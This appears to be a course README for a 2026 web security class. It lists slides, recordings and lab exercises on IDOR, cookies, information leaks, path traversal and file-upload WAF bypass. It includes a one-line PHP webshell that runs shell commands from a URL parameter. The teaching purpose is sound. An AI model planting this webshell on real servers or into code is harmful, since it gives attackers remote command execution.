# 2026-SCAICT-WebSecurity

簡報：https://docs.google.com/presentation/d/1ppZk13Okv2W1gNf6h1xfiMu1JcRwJrS3ry0Wolze1kg/edit?usp=sharing

錄影：

* 上半場：https://youtube.com/live/hSzhTVixbT8
* 下半場：https://youtube.com/live/wn2K6EdxndQ

---

## Web basic

* HTTP、網頁基本架構
  * LAB1 shiba-shop
* IDOR
  * LAB1 IDOR
* Burp Suite 工具
  * LAB1 Redirect
  * LAB2 F1_website
* Cookie & Session
  * LAB1 Cookies

---

## Imformation Leak

* Robots.txt
  * LAB1 Robots.txt
* GitLeak
  * LAB2 GitLeak
* 路徑爆破

---

## Path Traversal

* 透過 `../` 訪問任意檔案
  * LAB1 pathwalker
  * LAB2 pathwalker-waf

---

## Webshell

```
<?php system($_GET["cmd"]); ?>
```

* WAF Bypass
  * LAB1 uploader
  * LAB2 uploader-waf
